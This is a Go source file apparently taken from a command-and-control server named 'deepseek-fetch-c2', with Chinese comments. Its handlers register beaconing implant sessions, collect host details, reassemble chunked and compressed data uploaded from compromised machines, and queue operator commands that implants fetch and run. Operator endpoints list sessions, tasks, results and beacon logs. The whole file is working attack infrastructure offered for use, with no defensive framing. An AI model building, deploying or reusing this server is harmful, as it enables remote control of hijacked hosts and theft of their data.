package main

import (
	"bytes"
	"compress/zlib"
	"encoding/json"
	"io"
	"net/http"
	"sort"
	"strconv"
	"strings"
	"time"

	"deepseek-fetch-c2/internal/proto"
)

// ---------- 响应工具 ----------

func writeBytes(w http.ResponseWriter, code int, body []byte) {
	w.Header().Set("Content-Type", "text/plain; charset=utf-8")
	w.Header().Set("Content-Length", strconv.Itoa(len(body)))
	w.Header().Set("Cache-Control", "no-store")
	w.WriteHeader(code)
	_, _ = w.Write(body)
}

func writeJSON(w http.ResponseWriter, code int, v any) {
	b, _ := json.MarshalIndent(v, "", " ")
	w.Header().Set("Content-Type", "application/json; charset=utf-8")
	w.Header().Set("Content-Length", strconv.Itoa(len(b)))
	w.Header().Set("Cache-Control", "no-store")
	w.WriteHeader(code)
	_, _ = w.Write(b)
}

func strDefault(s, d string) string {
	if s == "" {
		return d
	}
	return s
}

// ---------- /c2 beacon ----------

func (s *Server) handleC2(w http.ResponseWriter, r *http.Request) {
	q := r.URL.Query()
	cid := strDefault(q.Get("i"), "unknown")
	seq := strDefault(q.Get("s"), "0")
	rid := q.Get("rid")
	tid := q.Get("t")
	h := q.Get("h")
	z := q.Get("z")
	idx, _ := strconv.Atoi(q.Get("c"))
	total, _ := strconv.Atoi(q.Get("n"))
	data := q.Get("d")

	s.appendJSONL("beacons.jsonl", BeaconRecord{
		Ts: now(), CID: cid, Seq: seq, Rid: rid, Chunk: idx,
		Total: total, DLen: len(data), Tid: tid, Register: h != "",
	})

	task, err := s.processBeacon(cid, seq, rid, idx, total, data, tid, h, z)
	if err != nil {
		s.appendJSONL("errors.jsonl", map[string]any{
			"ts": now(), "cid": cid, "seq": seq, "err": err.Error(),
		})
		task = proto.Task{}
	}
	writeBytes(w, http.StatusCreated, proto.EncodeBeaconResponse(task))
}

func (s *Server) processBeacon(cid, seq, rid string, idx, total int,
	data, tid, h, z string) (proto.Task, error) {
	s.mu.Lock()
	defer s.mu.Unlock()

	// 1) session 注册 / 心跳
	sessions := s.loadSessions()
	if sessions == nil {
		sessions = map[string]*SessionRecord{}
	}
	sess := sessions[cid]
	if sess == nil {
		sess = &SessionRecord{CID: cid, FirstSeen: now()}
		sessions[cid] = sess
	}
	sess.LastSeen = now()
	sess.LastSeq = seq
	sess.Beacons++
	if h != "" {
		if raw, err := proto.B64URLDecode(h); err == nil {
			var info map[string]any
			if json.Unmarshal(raw, &info) == nil && info != nil {
				sess.Host = info
			}
		}
		sess.RegisteredAt = now()
	}
	if err := s.saveJSON("sessions.json", sessions); err != nil {
		return proto.Task{}, err
	}

	// 2) 上传分片组装
	if rid != "" && total >= 1 {
		ups := s.loadUploads()
		if ups == nil {
			ups = map[string]*UploadRecord{}
		}
		rec := ups[rid]
		if rec == nil {
			rec = &UploadRecord{CID: cid, Tid: tid, Total: total, Chunks: map[string]string{}}
			ups[rid] = rec
		}
		if rec.Chunks == nil {
			rec.Chunks = map[string]string{}
		}
		rec.Chunks[strconv.Itoa(idx)] = data
		if z != "" {
			rec.Enc = "z"
		}
		if !rec.Done && len(rec.Chunks) >= rec.Total {
			var sb strings.Builder
			for i := 0; i < rec.Total; i++ {
				sb.WriteString(rec.Chunks[strconv.Itoa(i)])
			}
			wireLen := 0
			raw, err := proto.B64URLDecode(sb.String())
			if err != nil {
				s.appendJSONL("errors.jsonl", map[string]any{
					"ts": now(), "rid": rid, "err": "b64:" + err.Error(),
				})
			} else {
				wireLen = len(raw)
				if rec.Enc == "z" {
					if zr, zerr := zlib.NewReader(bytes.NewReader(raw)); zerr == nil {
						if dec, derr := io.ReadAll(zr); derr == nil {
							raw = dec
						} else {
							s.appendJSONL("errors.jsonl", map[string]any{
								"ts": now(), "rid": rid, "err": "zlib:" + derr.Error(),
							})
						}
						_ = zr.Close()
					}
				}
			}
			rec.Done = true
			rec.AssembledLen = len(raw)
			s.appendJSONL("results.jsonl", ResultRecord{
				Ts: now(), CID: cid, Rid: rid, TaskID: tid, Seq: seq,
				Len: len(raw), WireLen: wireLen, Text: string(raw),
			})
			// 结果到齐 => 对应任务 done
			if tid != "" {
				tasks := s.loadTasks()
				if tasks == nil {
					tasks = map[string][]TaskRecord{}
				}
				list := tasks[cid]
				for i := range list {
					if list[i].ID == tid {
						list[i].Status = "done"
						list[i].DoneAt = now()
						list[i].Rid = rid
					}
				}
				tasks[cid] = list
				_ = s.saveJSON("tasks.json", tasks)
			}
		}
		if err := s.saveJSON("uploads.json", ups); err != nil {
			return proto.Task{}, err
		}
	}

	// 3) 超时重投 + 下发（同一 session 同时只允许 1 个 in-flight）
	tasks := s.loadTasks()
	if tasks == nil {
		tasks = map[string][]TaskRecord{}
	}
	list := tasks[cid]
	dirty := false
	nowSec := now()
	for i := range list {
		if list[i].Status == "delivered" && nowSec-list[i].DeliveredAt > s.TaskTimeout.Seconds() {
			list[i].Status = "queued"
			list[i].RequeuedAt = nowSec
			list[i].Requeues++
			dirty = true
		}
	}
	inFlight := false
	for i := range list {
		if list[i].Status == "delivered" {
			inFlight = true
			break
		}
	}
	var payload proto.Task
	if !inFlight {
		for i := range list {
			if list[i].Status == "queued" {
				list[i].Status = "delivered"
				list[i].DeliveredAt = nowSec
				list[i].DeliveredSeq = seq
				payload = proto.Task{ID: list[i].ID, Cmd: list[i].Cmd, Seq: seq}
				dirty = true
				break
			}
		}
	}
	if dirty {
		tasks[cid] = list
		_ = s.saveJSON("tasks.json", tasks)
	}
	return payload, nil
}

// ---------- /op/* 操作端接口 ----------

type SessionView struct {
	CID         string         `json:"cid"`
	Online      bool           `json:"online"`
	LastSeen    float64        `json:"last_seen"`
	LastSeenAgo float64        `json:"last_seen_ago"`
	FirstSeen   float64        `json:"first_seen"`
	Beacons     int            `json:"beacons"`
	Host        map[string]any `json:"host"`
	Queued      int            `json:"queued"`
	InFlight    int            `json:"in_flight"`
	Done        int            `json:"done"`
}

func hostInterval(host map[string]any) float64 {
	if host != nil {
		if v, ok := host["interval"].(float64); ok && v > 0 {
			return v
		}
	}
	return 5
}

func (s *Server) handleOpSessions(w http.ResponseWriter, r *http.Request) {
	s.mu.Lock()
	sessions := s.loadSessions()
	tasks := s.loadTasks()
	s.mu.Unlock()
	nowSec := now()
	out := make([]SessionView, 0, len(sessions))
	for cid, sess := range sessions {
		interval := hostInterval(sess.Host)
		win := s.OnlineWindow.Seconds()
		if v := interval * 4; v > win {
			win = v
		}
		ago := nowSec - sess.LastSeen
		list := tasks[cid]
		v := SessionView{
			CID: cid, Online: ago <= win, LastSeen: sess.LastSeen,
			LastSeenAgo: ago, FirstSeen: sess.FirstSeen, Beacons: sess.Beacons,
			Host: sess.Host,
		}
		if v.Host == nil {
			v.Host = map[string]any{}
		}
		for _, t := range list {
			switch t.Status {
			case "queued":
				v.Queued++
			case "delivered":
				v.InFlight++
			case "done":
				v.Done++
			}
		}
		out = append(out, v)
	}
	sort.Slice(out, func(i, j int) bool { return out[i].LastSeen > out[j].LastSeen })
	writeJSON(w, http.StatusOK, out)
}

func (s *Server) handleOpAdd(w http.ResponseWriter, r *http.Request) {
	q := r.URL.Query()
	cid, cmd := q.Get("i"), q.Get("cmd")
	if cid == "" || cmd == "" {
		writeJSON(w, http.StatusBadRequest, map[string]string{"error": "need i and cmd"})
		return
	}
	s.mu.Lock()
	tasks := s.loadTasks()
	if tasks == nil {
		tasks = map[string][]TaskRecord{}
	}
	list := tasks[cid]
	tid := strconv.FormatInt(time.Now().UnixMilli()%100000000, 10)
	for hasTaskID(list, tid) {
		n, _ := strconv.ParseInt(tid, 10, 64)
		tid = strconv.FormatInt((n+1)%100000000, 10)
	}
	list = append(list, TaskRecord{ID: tid, Cmd: cmd, Status: "queued", CreatedAt: now()})
	tasks[cid] = list
	err := s.saveJSON("tasks.json", tasks)
	s.mu.Unlock()
	if err != nil {
		writeJSON(w, http.StatusInternalServerError, map[string]string{"error": err.Error()})
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"ok": true, "id": tid, "session": cid})
}

func hasTaskID(list []TaskRecord, id string) bool {
	for _, t := range list {
		if t.ID == id {
			return true
		}
	}
	return false
}

func (s *Server) handleOpTasks(w http.ResponseWriter, r *http.Request) {
	q := r.URL.Query()
	cid, tid := q.Get("i"), q.Get("id")
	s.mu.Lock()
	tasks := s.loadTasks()
	s.mu.Unlock()
	if cid != "" {
		list := tasks[cid]
		if tid != "" {
			filtered := make([]TaskRecord, 0, 1)
			for _, t := range list {
				if t.ID == tid {
					filtered = append(filtered, t)
				}
			}
			list = filtered
		}
		if list == nil {
			list = []TaskRecord{}
		}
		writeJSON(w, http.StatusOK, list)
		return
	}
	if tasks == nil {
		tasks = map[string][]TaskRecord{}
	}
	writeJSON(w, http.StatusOK, tasks)
}

func (s *Server) handleOpResults(w http.ResponseWriter, r *http.Request) {
	q := r.URL.Query()
	cid, tid := q.Get("i"), q.Get("t")
	all := readJSONL[ResultRecord](s.file("results.jsonl"))
	filtered := make([]ResultRecord, 0, len(all))
	for _, rec := range all {
		if cid != "" && rec.CID != cid {
			continue
		}
		if tid != "" && rec.TaskID != tid {
			continue
		}
		filtered = append(filtered, rec)
	}
	if tid == "" {
		// 同一 task/rid 只保留最新一条
		order := make([]string, 0, len(filtered))
		latest := map[string]ResultRecord{}
		for _, rec := range filtered {
			key := rec.CID + "|" + rec.TaskID
			if rec.TaskID == "" {
				key = rec.CID + "|r|" + rec.Rid
			}
			if _, seen := latest[key]; !seen {
				order = append(order, key)
			}
			latest[key] = rec
		}
		out := make([]ResultRecord, 0, len(order))
		for _, k := range order {
			out = append(out, latest[k])
		}
		writeJSON(w, http.StatusOK, out)
		return
	}
	if len(filtered) > 50 {
		filtered = filtered[len(filtered)-50:]
	}
	if filtered == nil {
		filtered = []ResultRecord{}
	}
	writeJSON(w, http.StatusOK, filtered)
}

func (s *Server) handleOpBeacons(w http.ResponseWriter, r *http.Request) {
	all := readJSONL[BeaconRecord](s.file("beacons.jsonl"))
	if len(all) > 200 {
		all = all[len(all)-200:]
	}
	if all == nil {
		all = []BeaconRecord{}
	}
	writeJSON(w, http.StatusOK, all)
}
